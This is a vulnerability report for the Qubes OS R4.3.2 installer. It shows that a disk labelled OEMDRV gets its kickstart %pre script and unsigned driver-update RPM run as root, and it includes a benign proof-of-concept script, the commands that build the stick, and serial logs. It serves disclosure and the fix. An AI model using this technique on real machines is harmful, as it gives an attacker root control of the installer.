### Qubes OS release

R4.3.2 (`Qubes-R4.3.2-x86_64.iso`, `anaconda-41.35-3.fc41`)

### Brief summary

A compromised qube can get its own commands run as root in the Qubes OS installer, outside the qube. It needs write access to a USB drive or another disk that is still attached at the next install or reinstall. By default the installer then looks for a volume labelled `OEMDRV` and runs the kickstart file and the unsigned driver-update packages on it. No boot menu entry shows this lookup, which comes from upstream Anaconda and isn't the `QUBES_OEM` entry. Shown in KVM with the R4.3.2 ISO and a stick that I prepared by hand: the installer ran a `%pre` script and an unsigned driver-update RPM from it as root.

### Steps to reproduce

1. Write this `ks.cfg`:

```
%pre
echo "OEMDRV-KS: /ks.cfg from attached volume executed as uid=$(id -u) ($(id -un))" > /dev/console
%end
```

2. Put it on a FAT image labelled `OEMDRV` and attach the image as a USB stick: `dd if=/dev/zero of=stick.img bs=1M count=32 && mkfs.vfat -n OEMDRV stick.img && mcopy -i stick.img ks.cfg ::`
3. Boot the ISO with the kernel arguments of the entry "Install Qubes OS R4.3.2", but without `quiet` and with `console=hvc0`, so that the serial console shows the output. Don't add `inst.ks=` or `inst.dd=`.

My run passed these arguments to the kernel from QEMU directly, not through the boot menu. The stick also held an unsigned driver-update RPM (the files `rhdd3` and `rpms/x86_64/*.rpm`). Its payload printed the `OEMDRV-DD` line below.

### Expected behavior

The installer ignores the stick and starts the interactive install, as it did in the control run with the same stick labelled `NOTOEM`.

### Actual behavior

The `%pre` script ran as root, and the installer went on as an automated install. The payload of the driver-update RPM ran as root too, before the installer started. These are selected lines of the serial log:

```
[    0.667592] Kernel command line: inst.repo=hd:LABEL=QUBES-R4-3-2-X86-64 plymouth.ignore-serial-consoles console=hvc0
OEMDRV-DD: unsigned driver-update RPM from OEMDRV executed as uid=0 (root)
anaconda 41.35-3.fc41 for Qubes OS R4.3 started.
17:13:26 Running pre-installation scripts
OEMDRV-KS: /ks.cfg from attached volume executed as uid=0 (root)
17:13:28 Not asking for VNC because of an automated install
```

### Additional information

I stopped before installing the system, so nothing here shows an effect on the installed system.

Workaround: disconnect every drive except the installer before you boot it. For internal disks, check with `sudo blkid -L OEMDRV` in dom0 before a reinstall.

Two dracut hooks of upstream Anaconda look for the label: `kickstart-genrules.sh` and `driver-updates-genrules.sh`. Unattended Qubes installs use the `QUBES_OEM` entry instead.

Fix: QubesOS/qubes-anaconda#43.

[Test record](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/e970615be0032ceb6324c143c15bdce27b775d09/proofs/QubesOS__qubes-anaconda__no-auto-oemdrv/README.md) and serial logs: [run](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/e970615be0032ceb6324c143c15bdce27b775d09/proofs/QubesOS__qubes-anaconda__no-auto-oemdrv/1-before-stock-oemdrv-serial.log), [control](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/e970615be0032ceb6324c143c15bdce27b775d09/proofs/QubesOS__qubes-anaconda__no-auto-oemdrv/2-control-stock-notoem-serial.log). In the logs the two marker lines start with a test label, which I cut here.

<details><summary>Selected lines of both serial logs, in log order (terminal control codes and the test label cut)</summary>

```
== stick labelled OEMDRV
[    0.667592] Kernel command line: inst.repo=hd:LABEL=QUBES-R4-3-2-X86-64 plymouth.ignore-serial-consoles console=hvc0
[   16.230233] usb-storage 2-1:1.0: USB Mass Storage device detected
[   17.331732] sd 7:0:0:0: [sda] Attached SCSI removable disk
OEMDRV-DD: unsigned driver-update RPM from OEMDRV executed as uid=0 (root)
Starting installer, one moment...
anaconda 41.35-3.fc41 for Qubes OS R4.3 started.
17:13:26 Running pre-installation scripts
OEMDRV-KS: /ks.cfg from attached volume executed as uid=0 (root)
17:13:28 Not asking for VNC because of an automated install

== control: the same stick labelled NOTOEM
[    0.653649] Kernel command line: inst.repo=hd:LABEL=QUBES-R4-3-2-X86-64 plymouth.ignore-serial-consoles console=hvc0
[   16.059785] usb-storage 2-1:1.0: USB Mass Storage device detected
[   17.215980] sd 7:0:0:0: [sda] Attached SCSI removable disk
Starting installer, one moment...
anaconda 41.35-3.fc41 for Qubes OS R4.3 started.
Text mode provides a limited set of installation options. It does not offer
custom partitioning for full control over the disk layout. Would you like to use
VNC mode instead?
1) Start VNC
2) Use text mode
```

</details>

Models used: finding by Claude Fable 5.2, verification by Gemini 4 Carbon, review by Claude Opus 5.5, GPT 6.3 Astra and Gemini 4 Neon, text by Claude Fable 5.2.

Written with AI assistance.
